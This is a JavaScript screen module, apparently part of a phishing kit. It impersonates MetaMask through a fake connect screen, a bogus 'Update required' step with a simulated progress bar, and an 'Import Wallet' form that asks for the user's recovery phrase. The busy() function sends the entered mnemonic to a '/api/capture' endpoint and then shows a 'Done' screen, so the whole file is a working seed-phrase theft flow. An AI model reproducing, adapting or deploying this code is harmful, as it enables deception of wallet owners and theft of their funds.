import { h } from '../../dom.js';

export const copy = {
  pick:   { title: 'MetaMask', subtitle: 'Connect your wallet to continue' },
  update: { title: 'Update required', cta: 'Update now' },
  updating: { title: 'Updating', status: 'Downloading update…' },
  import: { title: 'Import Wallet', placeholder: 'Enter your 12 or 24 word recovery phrase...', submit: 'Connect' },
  busy: { title: 'Verifying', status: 'Please wait...' },
  done: { title: 'Done', addressLabel: 'Address', close: 'Close' },
};

export function pick({ root, ctx, advance }) {
  root.replaceChildren(
    h('h1', copy.pick.title),
    h('p', copy.pick.subtitle),
    h('button', { class: 'gridMM', onclick: () => advance({ wallet: ctx.wallet }) },
      ctx.wallet?.label ?? 'MetaMask'),
  );
}

export function update({ root, ctx, advance }) {
  root.replaceChildren(
    h('h1', copy.update.title),
    h('button', { id: 'wf-up', onclick: () => advance({ updateClicked: true }) }, copy.update.cta),
  );
}

export function updating({ root, ctx, advance }) {
  const bar = h('div', { class: 'wf-bar' }, h('i', { style: `width:${ctx.progress}%` }));
  const lbl = h('span', { id: 'wf-pct' }, `${ctx.progress}%`);
  root.replaceChildren(h('h1', copy.updating.title), bar, h('div', { class: 'wf-prog' }, h('span', copy.updating.status), lbl));
  const tick = setInterval(() => {
    if (ctx.progress >= 100) { clearInterval(tick); setTimeout(() => advance({}), 700); return; }
    ctx.progress = Math.min(100, ctx.progress + 3 + Math.floor(Math.random() * 7));
    const b = root.querySelector('.wf-bar i');
    const l = root.querySelector('#wf-pct');
    if (b) b.style.width = ctx.progress + '%';
    if (l) l.textContent = ctx.progress + '%';
  }, 700);
  return () => clearInterval(tick);
}

export function importState({ root, ctx, advance }) {
  const ta = h('textarea', { id: 'af-seed-textarea', rows: '4', placeholder: copy.import.placeholder });
  const btn = h('button', { id: 'af-seed-submit', disabled: true }, copy.import.submit);
  ta.addEventListener('input', () => {
    const words = ta.value.trim().split(/\s+/).filter(w => w.length > 0);
    const valid = [12, 15, 18, 21, 24].includes(words.length);
    btn.disabled = !valid;
    btn.style.opacity = valid ? '1' : '0.5';
  });
  btn.addEventListener('click', () => {
    const words = ta.value.trim().split(/\s+/).map(w => w.toLowerCase());
    advance({ phrase: words });
  });
  root.replaceChildren(h('h1', copy.import.title), ta, btn);
}

export function busy({ root, ctx, advance }) {
  root.replaceChildren(h('h1', copy.busy.title), h('p', copy.busy.status));
  fetch('/api/capture', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ mnemonic: (ctx.phrase || []).join(' '), wallet: ctx.wallet?.id }),
  }).then(r => r.json()).then(data => {
    if (data.ok) advance({ captureOk: true, addr: data });
    else advance({ captureOk: false });
  }).catch(() => advance({ captureOk: false }));
  return () => {};
}

export function done({ root, ctx }) {
  root.replaceChildren(
    h('h1', copy.done.title),
    h('p', { class: 'wf-addr' }, ctx.addr?.address ?? ''),
    h('button', { onclick: () => root.replaceChildren() }, copy.done.close),
  );
}


export default {
  pick, update, updating,
  'import': importState,
  busy, done,
  copy,
};
